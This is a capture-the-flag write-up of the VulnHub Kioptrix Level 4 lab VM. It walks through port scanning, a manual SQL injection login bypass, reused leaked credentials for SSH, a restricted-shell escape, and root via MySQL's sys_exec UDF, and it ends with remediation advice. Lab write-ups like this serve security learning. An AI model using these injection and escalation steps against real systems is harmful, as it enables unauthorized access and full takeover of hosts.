# Kioptrix Level 4

| Field | Value |
|-------|-------|
| **Source** | VulnHub |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Date Solved** | 2026-12-11 |
| **Techniques** | Enumeration, SQL Injection, Credential Reuse, Privilege Escalation |
| **Tools** | nmap, gobuster, sqlmap, mysql |

## Summary

*Kioptrix Level 4 (VulnHub) is a beginner Linux box on the familiar old Ubuntu 8.04 stack, this time with Samba exposed as well. The chain: enumerate the web login, confirm SQL injection from a leaked MySQL error, and bypass authentication by hand (sqlmap couldn't find it) using the username john — guessed from a /john directory gobuster turned up. The member page then leaks john's password, which is reused for SSH. SSH lands me in a restricted shell (lshell), which I break out of with a known escape. For root, I notice mysqld is running as the root user and has no root password, so I use the sys\_exec() UDF to add john to the admin group and sudo to root.*

## Target & scope

- **Platform / source:** VulnHub — Kioptrix Level 4 (VirtualBox VM)
- **Target:** 192.168.56.106 (host-only network)
- **Exposed services:** SSH 22, HTTP 80, Samba 139/445
- **Authorization:** self-hosted lab VM on my own network

## Enumeration

```txt
22/tcp  open  ssh          OpenSSH 4.7p1 Debian
80/tcp  open  http         Apache httpd 2.2.8 ((Ubuntu) PHP/5.2.4)
139/tcp open  netbios-ssn  Samba smbd 3.X - 4.X
445/tcp open  netbios-ssn  Samba smbd 3.X - 4.X
```

Directory enumeration found `/john` — a per-user directory hinting a valid username.

## Findings

1. **SQL injection — authentication bypass** in the login form.
2. **Verbose error leakage** — raw MySQL warning confirms the injection point.
3. **Username disclosure** — the `/john` directory.
4. **Credential reuse** — web password is also john's SSH password.
5. **Weak shell containment** — lshell has a trivial escape.
6. **MySQL running as root, with no root password** — combined with `sys_exec()` UDF = direct root.

## Exploitation

### 1. Confirm the SQL injection

A single quote in the password field returns:

```txt
Warning: mysql_num_rows(): supplied argument is not a valid MySQL result resource
```

sqlmap reported "not injectable" — but the manual `' OR 1=1 -- -` worked with username `john`.

### 2. Bypass the login

```txt
Username: john
Password: ' OR 1=1 -- -
```

The member area then displays: john / MyNameIsJohn, robert / ADGAdsafdfwt4gadfga==.

### 3. SSH as john

```bash
sudo update-crypto-policies --set LEGACY
ssh -o HostKeyAlgorithms=ssh-rsa -o KexAlgorithms=diffie-hellman-group1-sha1 john@192.168.56.106
```

### 4. Escape the restricted shell (lshell)

```bash
echo os.system('/bin/bash')
```

## Privilege escalation — MySQL running as root

```bash
ps aux | grep root
# /usr/sbin/mysqld --user=root
```

```bash
mysql -u root
```

```sql
SELECT sys_exec('usermod -a -G admin john');
EXIT;
```

```bash
sudo su
id
# uid=0(root) gid=0(root)
```

## Proof / flags

```bash
cat /root/congrats.txt
```

## Remediation

- **SQL injection — Critical.** Use parameterised queries.
- **Verbose errors — Medium.** Turn off error display in production.
- **Credential reuse — High.** Enforce unique credentials per service.
- **lshell is not a boundary — High.** Use proper isolation.
- **MySQL running as root + no password + UDF — Critical.** Run mysqld as a dedicated user, set a strong password, remove `sys_exec`.

## Lessons & what I looked up

- **Reliance this box:** Hint used.
- **Biggest learnings:** (1) a clean sqlmap run doesn't mean "not injectable"; (2) directory enumeration can leak usernames; (3) always check `ps aux` for processes running as root; (4) mysqld as root + `sys_exec` UDF = instant OS root.

> Two reusable patterns: **restricted-shell escapes** and **service-runs-as-root privesc**.

---

Related: Concept: SQL Injection (SQLi & SQLMap) · Concept: Shells (Bind, Reverse & Listeners) · Playbook: Network Service Exploitation (Foothold → Privesc)
